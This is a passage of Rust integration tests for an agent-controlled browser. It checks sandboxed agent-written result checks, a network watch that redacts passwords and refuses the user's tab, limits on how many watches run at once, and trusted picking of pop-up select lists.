        format!("{base}/wfpp/item/{{i}}?variant=gone5"),
    );
    let s = spawn(&mut a, "wfpp-plain", items(4..=6));
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"][3]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("error page")),
        "{s}"
    );
    save(&mut a, "wfpp-missing", format!("{base}/wfpp/item/x{{i}}"));
    let s = spawn(&mut a, "wfpp-missing", items(1..=1));
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"][0]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("answered 404")),
        "{s}"
    );
    drop(a);
    app.quit();
}

/// IT-345: a spawned run's expectations: the agent's checks of each item's result, in plain JavaScript, in a
/// context with only `res` and `expect`.
/// - An item laid out differently in a way reproduction can't see (`odd3`): without expectations its wrong result
///   passes; with one it is handed back (`skip`) and the rest finish.
/// - An item missing its price with no wait step to catch it (`odd7`): `pause` waits for the caller.
/// - `cancel` stops the run; a check that throws pauses it; on a checking item any failure diverges.
/// - The context has no `browser`, no call to the host, no `sleep`, no `args`; a source that doesn't compile is
///   refused at spawn.
#[test]
#[ignore]
fn it345_expectations() {
    use serde_json::json;
    let fx = Fixtures::start();
    let base = fx.url("");
    let base = base.trim_end_matches('/').to_string();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "expecter",
            "features": [pw_protocol::features::SPECULATIVE_WORKFLOWS]}),
    );
    let spec = |variant: &str, expect: Option<&str>| {
        let mut s = json!({
            "name": "wfpp-read",
            "scope": {"origin": "127.0.0.1"},
            "params": ["i"],
            "steps": [
                {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}?variant={variant}")},
                {"kind": "read", "into": "page"},
                {"kind": "result", "value": "{page}"}
            ]
        });
        if let Some(e) = expect {
            s["expect"] = json!(e);
        }
        s
    };
    let done = json!([
        {"params": {"i": 1}, "result": "Item 1 $13.00"},
        {"params": {"i": 2}, "result": "Item 2 $16.00"}
    ]);
    let items = |list: &[u32]| list.iter().map(|i| json!({"i": i})).collect::<Vec<_>>();
    let run = |a: &mut Agent, spec: Value, list: &[u32], tabs: u32| -> Value {
        let run = a.ok(
            "workflow.spawn",
            json!({"spec": spec, "done": done.clone(), "items": items(list), "tabs": tabs}),
        )["run"]
            .clone();
        for _ in 0..12 {
            let s = a.ok("workflow.status", json!({"run": run, "wait_ms": 10_000}));
            if !matches!(s["state"].as_str(), Some("running" | "queued")) {
                return s;
            }
        }
        panic!("the run never stopped");
    };
    let price = "expect(/\\$\\d+\\.\\d\\d/.test(res.result), 'skip', 'no price in dollars');";

    // odd3: its price is elsewhere ("19 TL"). Without expectations the wrong result passes.
    let s = run(&mut a, spec("odd3", None), &[4, 3, 5], 3);
    assert_eq!(s["state"], "done", "{s}");
    let three = s["items"][3]["result"].as_str().unwrap_or_default();
    assert!(three.contains("19 TL") && !three.contains('$'), "{s}");
    // With one, it is handed back and the rest finish.
    let s = run(&mut a, spec("odd3", Some(price)), &[4, 3, 5], 3);
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(s["items"][3]["state"], "skipped", "{s}");
    assert!(
        s["items"][3]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("no price in dollars")),
        "{s}"
    );
    assert_eq!(s["done"], 4, "{s}");

    // odd7 with no wait step: `pause` waits for the caller.
    let s = run(
        &mut a,
        spec(
            "odd7",
            Some("expect(res.result.includes('$'), 'pause', 'no price');"),
        ),
        &[6, 7, 8],
        1,
    );
    assert_eq!(s["state"], "needs_input", "{s}");
    assert_eq!(s["items"][3]["state"], "needs_input", "{s}");

    // cancel: the run stops; what finished stays.
    let s = run(
        &mut a,
        spec(
            "",
            Some("expect(res.params.i !== 5, 'cancel', 'stop at 5');"),
        ),
        &[4, 5, 6, 7],
        1,
    );
    assert_eq!(s["state"], "cancelled", "{s}");
    assert_eq!(s["items"][3]["state"], "cancelled", "{s}");
    assert!(
        s["items"][3]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("stop at 5")),
        "{s}"
    );
    assert_eq!(s["done"], 3, "{s}");

    // A check that throws pauses the run.
    let s = run(
        &mut a,
        spec("", Some("if (res.params.i === 5) throw new Error('boom');")),
        &[4, 5],
        1,
    );
    assert_eq!(s["state"], "needs_input", "{s}");
    assert!(
        s["items"][3]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("threw") && r.contains("boom")),
        "{s}"
    );

    // Only `res` and `expect`: nothing reaches out.
    let none = "expect([typeof browser, typeof __pw_call, typeof __pw_sleep, typeof sleep, typeof args, typeof log]\
                .every((t) => t === 'undefined'), 'cancel', 'a way out');\
                expect(Object.isFrozen(res) && Object.isFrozen(res.params), 'cancel', 'res can change');";
    let s = run(&mut a, spec("", Some(none)), &[3, 4], 3);
    assert_eq!(s["state"], "done", "{s}");
    // Reaching for the browser throws; on a checking item that diverges, and the run doesn't resume.
    let s = run(
        &mut a,
        spec("", Some("await browser.open('https://example.com');")),
        &[3],
        1,
    );
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"][0]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("browser")),
        "{s}"
    );
    assert!(
        fx.requests().iter().all(|r| !r.contains("example.com")),
        "nothing went out"
    );

    // A pattern written from what the read tool showed (Markdown) finds nothing in a plain-text read: the reason
    // says how to read Markdown, and with it the run goes.
    let heading = |markdown: bool| {
        json!({
            "name": "wfpp-heading",
            "scope": {"origin": "127.0.0.1"},
            "params": ["i"],
            "steps": [
                {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}")},
                {"kind": "read", "into": "page", "markdown": markdown},
                {"kind": "match", "into": "name", "from": "page", "pattern": "^# (Item \\d+)"},
                {"kind": "result", "value": "{name}"}
            ]
        })
    };
    let s = run(&mut a, heading(false), &[3], 1);
    assert_eq!(s["state"], "diverged", "{s}");
    assert!(
        s["items"][0]["reason"]
            .as_str()
            .is_some_and(|r| r.contains("markdown: true")),
        "{s}"
    );
    let names =
        json!([{"params": {"i": 1}, "result": "Item 1"}, {"params": {"i": 2}, "result": "Item 2"}]);
    let id = a.ok(
        "workflow.spawn",
        json!({"spec": heading(true), "done": names, "items": items(&[3])}),
    )["run"]
        .clone();
    let s = a.ok("workflow.status", json!({"run": id, "wait_ms": 30_000}));
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(s["items"][2]["result"], "Item 3", "{s}");

    // A result may be an object of values, as a model writes it: each text filled in its place, and the agent's own
    // values compared field by field.
    let fields = json!({
        "name": "wfpp-fields",
        "scope": {"origin": "127.0.0.1"},
        "params": ["i"],
        "steps": [
            {"kind": "open", "url": format!("{base}/wfpp/item/{{i}}")},
            {"kind": "read", "into": "page", "markdown": true},
            {"kind": "match", "into": "name", "from": "page", "pattern": "^# (Item \\d+)"},
            {"kind": "match", "into": "price", "from": "page", "pattern": "(\\$\\d+\\.\\d\\d)"},
            {"kind": "result", "value": {"name": "{name}", "price": "{price}"}}
        ]
    });
    let own = json!([
        {"params": {"i": 1}, "result": {"name": "Item 1", "price": "$13.00"}},
        {"params": {"i": 2}, "result": {"price": "$16.00"}}
    ]);
    let id = a.ok(
        "workflow.spawn",
        json!({"spec": fields, "done": own, "items": items(&[3])}),
    )["run"]
        .clone();
    let s = a.ok("workflow.status", json!({"run": id, "wait_ms": 30_000}));
    assert_eq!(s["state"], "done", "{s}");
    assert_eq!(
        s["items"][2]["result"],
        json!({"name": "Item 3", "price": "$19.00"}),
        "{s}"
    );

    // A source that doesn't compile is refused at spawn.
    assert_eq!(
        a.call(
            "workflow.spawn",
            json!({"spec": spec("", Some("expect(")), "done": done, "items": items(&[3])})
        ),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .is_some_and(|m| m.contains("doesn't compile")),
        "{}",
        a.last_error
    );
    drop(a);
    app.quit();
}

/// A GET on the fixture server, its body.
fn ureq_get(url: &str) -> String {
    use std::io::{Read, Write};
    let rest = url.strip_prefix("http://").unwrap();
    let (host, path) = rest.split_once('/').unwrap();
    let mut s = std::net::TcpStream::connect(host).unwrap();
    write!(
        s,
        "GET /{path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n"
    )
    .unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    out.split_once("\r\n\r\n")
        .map(|(_, b)| b.to_string())
        .unwrap_or_default()
}

/// IT-396 (D-47): requests a page makes after its load, read from inside the browser on a host the proxy only
/// tunnels, without decryption. A watch records a search's fetch and a sign-in's post, each in the `requests` of the
/// action that sent it; a password typed, filled from a saved sign-in, or given by the user appears nowhere (as it
/// is, form-encoded or escaped). The server sees the same headers in the same order as without the watch; the page's
/// world shows nothing (no console formatting, no pause at `debugger`), also in the page process a cross-site
/// navigation brings; the back-forward cache still works. A capture reads the load and leaves the page watched;
/// stopping, a crash and turning contents off end the watch with the inspector detached; the user's tab is refused.
#[test]
#[ignore]
fn it396_requests_after_the_load() {
    use serde_json::json;
    let tls = pw_stress::tls_fixture::TlsFixture::start();
    let fx = Fixtures::start();
    let hosts = format!(
        "fixture.test:443=127.0.0.1:{p},other.test:443=127.0.0.1:{p}",
        p = tls.port()
    );
    let roots = tls.ca_file().display().to_string();
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(profile.path().join("network-contents"), b"").unwrap();
    let mut app = App::launch_env_in(
        profile,
        &["--control", &fx.url("/page?title=Human")],
        &[
            ("PUROWSER_NET_HOSTS", &hosts),
            ("PUROWSER_TEST_PAGE_ROOTS", &roots),
        ],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "watcher"}));
    let config = a.ok("net.config", json!({}));
    assert_eq!(
        (config["contents"].clone(), config["decrypt"].clone()),
        (json!(true), json!(false))
    );
    // Response bodies are off by default in the user's browser.
    a.ok("net.config", json!({"bodies": true}));
    let tab_of = |p: &Value| -> u64 {
        p.as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let page_entry = |a: &mut Agent, p: &Value| -> Value {
        a.ok("page.list", json!({}))["pages"]
            .as_array()
            .unwrap()
            .iter()
            .find(|x| x["page"] == *p)
            .cloned()
            .unwrap_or(Value::Null)
    };
    let until_page = |a: &mut Agent, p: &Value, url: &str, title: &str| {
        let t = Instant::now();
        loop {
            let e = page_entry(a, p);
            if e["url"].as_str().is_some_and(|u| u.starts_with(url))
                && e["title"].as_str().is_some_and(|x| x.starts_with(title))
                && e["loading"] == false
            {
                return e;
            }
            assert!(t.elapsed() < Duration::from_secs(15), "{url} {title}: {e}");
            std::thread::sleep(Duration::from_millis(50));
        }
    };
    let connected = |app: &mut App, p: &Value| -> bool {
        app.call(Command::InspectorConnected {
            tab: Some(tab_of(p)),
        }) == true
    };
    let header_names = |raw: &str| -> Vec<String> {
        raw.lines()
            .skip(1)
            .take_while(|l| l.contains(": "))
            .map(|l| l.split(':').next().unwrap().to_string())
            .collect()
    };
    let last_raw = |path: &str| -> String {
        tls.raw_requests()
            .into_iter()
            .rev()
            .find(|r| r.lines().next().is_some_and(|l| l.contains(path)))
            .unwrap_or_default()
    };
    let p = a.ok("page.open", json!({"url": "https://fixture.test/app"}))["page"].clone();
    until_page(&mut a, &p, "https://fixture.test/app", "app");
    let search = |a: &mut Agent, q: &str| -> Value {
        a.ok(
            "act.type",
            json!({"page": p, "target": {"selector": "#q"}, "text": q, "clear": true}),
        );
        a.ok(
            "act.click",
            json!({"page": p, "target": {"selector": "#go"}}),
        )
    };

    // Unwatched: the search goes out, and nothing of it is readable.
    let r = search(&mut a, "one");
    assert!(
        !r["effects"]["requests"].to_string().contains("/api/search"),
        "{r}"
    );
    let unwatched = header_names(&last_raw("/api/search?q=one"));
    assert!(unwatched.len() > 5, "{unwatched:?}");

    // Watched: the next search is in the click's requests and in the list, with its answer.
    let w = a.ok("net.watch", json!({"page": p}));
    assert_eq!(w["watching"], true, "{w}");
    assert!(connected(&mut app, &p));
    let r = search(&mut a, "two");
    assert!(
        r["effects"]["requests"]
            .to_string()
            .contains("GET https://fixture.test/api/search?q=two 200"),
        "{r}"
    );
    assert_eq!(header_names(&last_raw("/api/search?q=two")), unwatched);
    let list = a.ok("net.list", json!({"page": p, "url": "/api/search?q=two"}));
    assert_eq!(list["watching"], json!([p]), "{list}");
    let found = &list["exchanges"][0];
    assert!(found.is_object(), "q=two not listed: {list}");
    let full = a.ok("net.get", json!({"id": found["id"]}));
    assert!(full.to_string().contains("found two"), "{full}");
    assert_eq!(found["rule"], "inspector", "{found}");

    // A frontend nobody has asked anything for a while still hears everything as it comes: a search sent just
    // before a cross-site navigation is recorded at once (hidden, it used to be put to sleep, and the request was
    // lost with the page), and with its answer when the page's process could still give it. Nothing here asks the
    // frontend until the list.
    std::thread::sleep(Duration::from_secs(6));
    app.call(Command::Eval {
        tab: Some(tab_of(&p)),
        js: "document.getElementById('q').value = 'four'; document.getElementById('go').click(); \
             location.href = 'https://other.test/app'; 'ok'"
            .into(),
    });
    until_page(&mut a, &p, "https://other.test/app", "app");
    let listed = a.ok("net.list", json!({"page": p, "url": "/api/search?q=four"}));
    let four = listed["exchanges"][0].clone();
    assert!(
        four.is_object(),
        "q=four (sent as the page left) not listed: {listed}"
    );
    assert_eq!(four["status"], 200, "{four}");
    let full = a.ok("net.get", json!({"id": four["id"]}));
    if let Some(text) = full["response_body"]["text"].as_str() {
        assert!(text.contains("found four"), "{full}");
    }
    a.ok(
        "page.navigate",
        json!({"page": p, "url": "https://fixture.test/app"}),
    );
    until_page(&mut a, &p, "https://fixture.test/app", "app");

    // Attaching never shows: a page that logs and hits `debugger` every 2 ms while a watch attaches sees neither.
    let q = a.ok("page.open", json!({"url": "https://fixture.test/app"}))["page"].clone();
    until_page(&mut a, &q, "https://fixture.test/app", "app");
    app.call(Command::Eval {
        tab: Some(tab_of(&q)),
        js: "window.__seen = false; window.__paused = 0; \
             const o = {get x() { window.__seen = true; return 1; }}; \
             window.__probe = setInterval(() => { console.log(o); const t = performance.now(); debugger; \
             if (performance.now() - t > 30) window.__paused += 1; }, 2); 'ok'"
            .into(),
    });
    assert_eq!(a.ok("net.watch", json!({"page": q}))["watching"], true);
    std::thread::sleep(Duration::from_millis(500));
    let probe = app.call(Command::Eval {
        tab: Some(tab_of(&q)),
        js: "clearInterval(window.__probe); String(window.__seen) + '/' + window.__paused".into(),
    });
    assert_eq!(probe, "false/0", "the page saw the inspector attach");
    a.ok("net.watch", json!({"page": q, "on": false}));

    // Sign-ins: typed (JSON), from a saved sign-in (form-encoded), given by the user (JSON). The posts are recorded,
    // and no password shows anywhere.
    let typed = "Typed&Pässwort 1";
    let saved = "Saved&Pässwort 2";
    let given = "Given&Pässwort 3";
    let sign_in = |a: &mut Agent, p: &Value| -> Value {
        a.ok(
            "act.click",
            json!({"page": p, "target": {"selector": "form button"}}),
        )
    };
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#email"}, "text": "ada@example.com"}),
    );
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#pw"}, "text": typed}),
    );
    let signed = sign_in(&mut a, &p);
    if !signed["effects"]["requests"]
        .to_string()
        .contains("POST https://fixture.test/api/login 200")
    {
        panic!("sign-in: {signed}");
    }
    assert!(
        last_raw("/api/login").contains("Typed&Pässwort 1"),
        "the page sent it as typed"
    );

    a.ok(
        "credential.add",
        json!({"site": "fixture.test", "username": "ada", "password": saved}),
    );
    a.ok(
        "page.navigate",
        json!({"page": p, "url": "https://fixture.test/app?form"}),
    );
    until_page(&mut a, &p, "https://fixture.test/app?form", "app");
    a.ok(
        "act.type",
        json!({"page": p, "target": {"selector": "#email"}, "text": "ada@example.com"}),
    );
    a.ok(
        "act.fill_credential",
        json!({"page": p, "target": {"selector": "#pw"}, "field": "password"}),
    );
    let signed = sign_in(&mut a, &p);
    assert!(
        signed["effects"]["requests"]
            .to_string()
            .contains("POST https://fixture.test/api/login 200"),
        "{signed}"
    );
    assert!(
        last_raw("/api/login").contains("Saved%26P%C3%A4sswort+2"),
        "form-encoded: {}",
        last_raw("/api/login")
    );

    a.ok(
        "page.navigate",
        json!({"page": p, "url": "https://fixture.test/app"}),
    );
    until_page(&mut a, &p, "https://fixture.test/app", "app");
    let asking = {
        let (path, page) = (app.profile().to_path_buf(), p.clone());
        std::thread::spawn(move || {
            let mut x = Agent::connect(&path);
            x.ok("hello", json!({"protocol": "0.1", "token": "watcher"}));
            x.call(
                "act.fill_secret",
                json!({"page": page, "target": {"selector": "#pw"}, "timeout_ms": 30_000}),
            )
        })
    };
    app.until("secret bar", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|b| b.contains("needs"))
    });
    app.call(Command::SetAgentSecret { text: given.into() });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    asking.join().unwrap().expect("filled");
    let signed = sign_in(&mut a, &p);
    assert!(
        signed["effects"]["requests"]
            .to_string()
            .contains("POST https://fixture.test/api/login 200"),
        "{signed}"
    );

    let logins = a.ok("net.list", json!({"page": p, "url": "/api/login"}))["exchanges"].clone();
    assert_eq!(logins.as_array().unwrap().len(), 3, "{logins}");
    let mut seen = vec![logins.to_string()];
    for e in logins.as_array().unwrap() {
        let full = a.ok("net.get", json!({"id": e["id"]}));
        assert!(
            full["request_body"].to_string().contains("⟦pw:secret⟧"),
            "{full}"
        );
        seen.push(full.to_string());
    }
    seen.push(a.ok("net.list", json!({}))["exchanges"].to_string());
    seen.push(a.ok("journal.query", json!({"limit": 1000})).to_string());
    seen.push(a.ok("events.poll", json!({"since": 0}))["events"].to_string());
    let learned = a.ok(
        "workflow.learn",
        json!({"name": "sign-in", "page": p, "inputs": {"email": "ada@example.com"}}),
    );
    seen.push(learned.to_string());
    for text in &seen {
        assert!(!text.contains("sswort"), "a password shows: {text}");
    }
    // Learning loaded the page again with its requests read, and the page stays watched.
    assert!(
        learned["notes"].to_string().contains("loaded again"),
        "{learned}"
    );
    assert!(connected(&mut app, &p));

    // The page's world, in the page process a cross-site navigation brings: no console formatting, no pause.
    let probe = "(() => { window.__seen = false; const o = new Image(); Object.defineProperty(o, 'id', {get() { window.__seen = true; return 'x'; }}); console.log(o); console.log({get x() { window.__seen = true; return 1; }}); console.dir(o); return 'ok'; })()";
    let quiet = |app: &mut App, p: &Value, what: &str| {
        app.call(Command::Eval {
            tab: Some(tab_of(p)),
            js: probe.into(),
        });
        std::thread::sleep(Duration::from_millis(500));
        let seen = app.call(Command::Eval {
            tab: Some(tab_of(p)),
            js: "String(window.__seen)".into(),
        });
        assert_eq!(
            seen, "false",
            "{what}: a console formatted the page's object"
        );
        let t = Instant::now();
        let paused = app.try_call(Command::Eval {
            tab: Some(tab_of(p)),
            js: "(() => { const a = performance.now(); debugger; return String(Math.round(performance.now() - a)); })()".into(),
        });
        // A pause lasts until someone resumes it; a statement that only runs takes a millisecond at most.
        let ran_ms: f64 = paused
            .as_ref()
            .ok()
            .and_then(|v| v.as_str())
            .and_then(|v| v.parse().ok())
            .unwrap_or(f64::MAX);
        assert!(ran_ms < 50.0, "{what}: paused at `debugger`: {paused:?}");
        assert!(t.elapsed() < Duration::from_secs(2), "{what}");
    };
    quiet(&mut app, &p, "same page");
    let t = Instant::now();
    app.call(Command::Eval {
        tab: Some(tab_of(&p)),
        js: "document.getElementById('go').click(); location.href = 'https://other.test/app'; 'ok'"
            .into(),
    });
    until_page(&mut a, &p, "https://other.test/app", "app loaded");
    assert!(
        t.elapsed() < Duration::from_secs(5),
        "the navigation waited {:?}",
        t.elapsed()
    );
    quiet(&mut app, &p, "after a cross-site navigation");
    let r = search(&mut a, "three");
    if !r["effects"]["requests"]
        .to_string()
        .contains("GET https://other.test/api/search?q=three 200")
    {
        panic!("three: {r}");
    }
    // The back-forward cache still restores the page.
    a.ok("page.back", json!({"page": p}));
    until_page(&mut a, &p, "https://fixture.test/app", "app restored");
    quiet(&mut app, &p, "back");

    // Stopping detaches it; a capture reads the load and leaves the page watched.
    assert_eq!(
        a.ok("net.watch", json!({"page": p, "on": false}))["watching"],
        false
    );
    let t = Instant::now();
    while connected(&mut app, &p) {
        assert!(
            t.elapsed() < Duration::from_secs(5),
            "still attached after stopping"
        );
        std::thread::sleep(Duration::from_millis(50));
    }
    assert!(a.ok("net.list", json!({"page": p}))["watching"].is_null());
    let c = a.ok("net.capture", json!({"page": p}));
    assert_eq!(
        (c["tunnelled"].clone(), c["watching"].clone()),
        (json!(true), json!(true)),
        "{c}"
    );
    assert!(c["exchanges"].as_u64().unwrap() >= 1, "{c}");
    assert!(connected(&mut app, &p));
    // A crash ends it at once; the inspector closes when the page has a process again.
    let _ = app.try_call(Command::KillWebProcess {
        tab: Some(tab_of(&p)),
    });
    let t = Instant::now();
    while !a.ok("net.list", json!({"page": p}))["watching"].is_null() {
        assert!(
            t.elapsed() < Duration::from_secs(5),
            "still watched after a crash"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
    a.ok("page.reload", json!({"page": p}));
    until_page(&mut a, &p, "https://fixture.test/app", "app");
    let t = Instant::now();
    while connected(&mut app, &p) {
        assert!(
            t.elapsed() < Duration::from_secs(5),
            "still attached after the crash and a reload"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
    // The user's tab, even one lent to the agent, is never watched.
    let path = app.profile().to_path_buf();
    let lend = std::thread::spawn(move || {
        let mut x = Agent::connect(&path);
        x.ok("hello", json!({"protocol": "0.1", "token": "watcher"}));
        x.call(
            "page.access_request",
            json!({"minutes": 5, "timeout_ms": 30_000}),
        )
    });
    app.until("request bar", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|b| b.starts_with("watcher asks to work in this tab"))
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    let lent = lend.join().unwrap().expect("allowed")["page"].clone();
    assert_eq!(
        a.call("net.watch", json!({"page": lent})),
        Err("forbidden".into())
    );
    // Turning contents off ends every watch.
    a.ok("net.watch", json!({"page": p}));
    assert!(connected(&mut app, &p));
    a.ok("net.config", json!({"contents": false}));
    let t = Instant::now();
    while connected(&mut app, &p) {
        assert!(
            t.elapsed() < Duration::from_secs(5),
            "still attached with contents off"
        );
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(
        a.call("net.watch", json!({"page": p})),
        Err("forbidden".into())
    );

    // The user's own Web Inspector has nothing of a watch's set-up: its console and debugger work as ever.
    let user_tab = tab_of(&lent);
    app.call(Command::Developer {
        action: "allow:on".into(),
    });
    app.call(Command::SelectTab { tab: user_tab });
    app.call(Command::Developer {
        action: "show".into(),
    });
    let t = Instant::now();
    let untouched = loop {
        let v = app.try_call(Command::InspectorEval {
            tab: Some(user_tab),
            js: "typeof WI === 'object' && WI.mainTarget ? [typeof window.__pwEarly, typeof window.__pwNet, \
                 String(WI.mainTarget.ConsoleAgent.enable).includes('Promise.resolve()')].join('/') : 'no'"
                .into(),
        });
        if let Ok(v) = &v
            && v != "no"
        {
            break v.clone();
        }
        assert!(
            t.elapsed() < Duration::from_secs(20),
            "the user's inspector didn't come up: {v:?}"
        );
        std::thread::sleep(Duration::from_millis(200));
    };
    assert_eq!(untouched, "undefined/undefined/false");
    app.quit();
}

/// IT-397 (D-47): how watches end. At most 3 at a time: a new watch of the same agent replaces its least recently
/// read one; another agent's is never ended for it (`limit_exceeded`); an agent's watches end with its last
/// connection; a watch nobody looks at ends after the idle time (shortened here); each one ended is detached.
#[test]
#[ignore]
fn it397_how_watches_end() {
    use serde_json::json;
    let tls = pw_stress::tls_fixture::TlsFixture::start();
    let fx = Fixtures::start();
    let hosts = format!("fixture.test:443=127.0.0.1:{}", tls.port());
    let roots = tls.ca_file().display().to_string();
    let profile = tempfile::tempdir().unwrap();
    std::fs::write(profile.path().join("network-contents"), b"").unwrap();
    let mut app = App::launch_env_in(
        profile,
        &["--control", &fx.url("/page?title=Human")],
        &[
            ("PUROWSER_NET_HOSTS", &hosts),
            ("PUROWSER_TEST_PAGE_ROOTS", &roots),
            ("PUROWSER_TEST_WATCH_IDLE_MS", "6000"),
        ],
    );
    app.wait(None, "finished", 0);
    let tab_of = |p: &Value| -> u64 {
        p.as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let connected = |app: &mut App, p: &Value| -> bool {
        app.call(Command::InspectorConnected {
            tab: Some(tab_of(p)),
        }) == true
    };
    let detached = |app: &mut App, p: &Value, what: &str| {
        let t = Instant::now();
        while connected(app, p) {
            assert!(
                t.elapsed() < Duration::from_secs(10),
                "{what}: still attached"
            );
            std::thread::sleep(Duration::from_millis(100));
        }
    };
    let open = |a: &mut Agent| -> Value {
        let p = a.ok("page.open", json!({"url": "https://fixture.test/app"}))["page"].clone();
        let t = Instant::now();
        while !a.ok("page.list", json!({}))["pages"]
            .as_array()
            .unwrap()
            .iter()
            .any(|x| x["page"] == p && x["title"].as_str().is_some_and(|t| t.starts_with("app")))
        {
            assert!(t.elapsed() < Duration::from_secs(15), "{p} didn't load");
            std::thread::sleep(Duration::from_millis(50));
        }
        p
    };
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "first"}));
    let pages: Vec<Value> = (0..4).map(|_| open(&mut a)).collect();
    for p in &pages[..3] {
        assert_eq!(a.ok("net.watch", json!({"page": p}))["watching"], true);
    }
    // The first is read last: the second is the least recently read, and gives way to the fourth.
    a.ok("net.list", json!({"page": pages[0]}));
    assert_eq!(
        a.ok("net.watch", json!({"page": pages[3]}))["watching"],
        true
    );
    detached(&mut app, &pages[1], "replaced");
    let mut watching: Vec<Value> = a.ok("net.list", json!({}))["watching"]
        .as_array()
        .unwrap()
        .clone();
    watching.sort_by_key(|p| p.to_string());
    let mut want = vec![pages[0].clone(), pages[2].clone(), pages[3].clone()];
    want.sort_by_key(|p| p.to_string());
    assert_eq!(watching, want);

    // Another agent can't take one of them.
    let mut b = Agent::connect(app.profile());
    b.ok("hello", json!({"protocol": "0.1", "token": "second"}));
    let mine = open(&mut b);
    assert_eq!(
        b.call("net.watch", json!({"page": mine})),
        Err("limit_exceeded".into())
    );
    for p in &pages {
        assert!(
            p == &pages[1] || connected(&mut app, p),
            "another agent's watch ended"
        );
    }
    // Once there is room, it can; and its watch ends with its connection.
    a.ok("net.watch", json!({"page": pages[0], "on": false}));
    assert_eq!(b.ok("net.watch", json!({"page": mine}))["watching"], true);
    drop(b);
    detached(&mut app, &mine, "its agent's last connection closed");

    // Nobody looks at the rest: they end after the idle time.
    detached(&mut app, &pages[2], "idle");
    detached(&mut app, &pages[3], "idle");
    assert!(a.ok("net.list", json!({}))["watching"].is_null());
    app.quit();
}

/// IT-398 (D-44): a pop-up list picked as a hand picks it. The pointer presses the list, its menu is answered without
/// ever showing, and the page gets a person's events: the press and the list's focus, no release or click on the
/// list, no key at all, trusted `input` and `change`; then the pointer moves with no button held, and the next click
/// is an ordinary one. Options sharing their first letter, in groups and after a disabled one, each picked right.
/// While a pick waits out a hand's time over the menu, the user types in their own tab, another agent clicks, and a
/// page closes under a pick: none of it stalls or breaks.
#[test]
#[ignore]
fn it398_a_pop_up_list_picked_as_a_hand_does() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/select")]);
    app.wait(None, "finished", 0);
    let tab_of = |p: &Value| -> u64 {
        p.as_str()
            .unwrap()
            .rsplit('.')
            .next()
            .unwrap()
            .parse()
            .unwrap()
    };
    let events = |app: &mut App, p: &Value| -> Vec<Value> {
        let raw = app.call(Command::Eval {
            tab: Some(tab_of(p)),
            js: "JSON.stringify(window.__ev)".into(),
        });
        serde_json::from_str(raw.as_str().unwrap_or("[]")).unwrap_or_default()
    };
    let value = |app: &mut App, p: &Value| -> String {
        app.call(Command::Eval {
            tab: Some(tab_of(p)),
            js: "document.getElementById('fruit').value".into(),
        })
        .as_str()
        .unwrap_or_default()
        .to_string()
    };
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "picker"}));
    let p = a.ok("page.open", json!({"url": fx.url("/select")}))["page"].clone();
    for label in ["Kiwi", "Kale", "Kumquat", "Kelp"] {
        let before = events(&mut app, &p).len();
        let r = a.ok(
            "act.select",
            json!({"page": p, "target": {"selector": "#fruit"}, "label": label}),
        );
        assert_eq!(r["trusted"], true, "{label}: {r}");
        assert_eq!(value(&mut app, &p), label);
        let seen: Vec<Value> = events(&mut app, &p).split_off(before);
        let on_list = |t: &str| {
            seen.iter()
                .filter(|e| e["type"] == t && e["on"] == "fruit")
                .count()
        };
        assert!(
            seen.iter().all(|e| e["trusted"] == true),
            "{label}: untrusted: {seen:?}"
        );
        // As in Safari: the first press after a pick has no `pointerdown` (WebKit keeps the button held for the
        // pointer after its menu took the release), only the press itself.
        let first = label == "Kiwi";
        assert_eq!(
            (on_list("pointerdown"), on_list("mousedown")),
            (usize::from(first), 1),
            "{label}: {seen:?}"
        );
        assert_eq!(
            (on_list("pointerup"), on_list("mouseup"), on_list("click")),
            (0, 0, 0),
            "{label}: the menu takes the release: {seen:?}"
        );
        assert!(
            !seen
                .iter()
                .any(|e| e["type"] == "keydown" || e["type"] == "keyup"),
            "{label}: no key: {seen:?}"
        );
        assert_eq!(
            (on_list("input"), on_list("change")),
            (1, 1),
            "{label}: {seen:?}"
        );
        let change = seen.iter().position(|e| e["type"] == "change").unwrap();
        let moved = seen[change..].iter().find(|e| e["type"] == "pointermove");
        assert!(
            moved.is_some_and(|m| m["buttons"] == 0),
            "{label}: the pointer moves on with no button held: {seen:?}"
        );
    }
    // The next click is an ordinary one.
    let before = events(&mut app, &p).len();
    a.ok(
        "act.click",
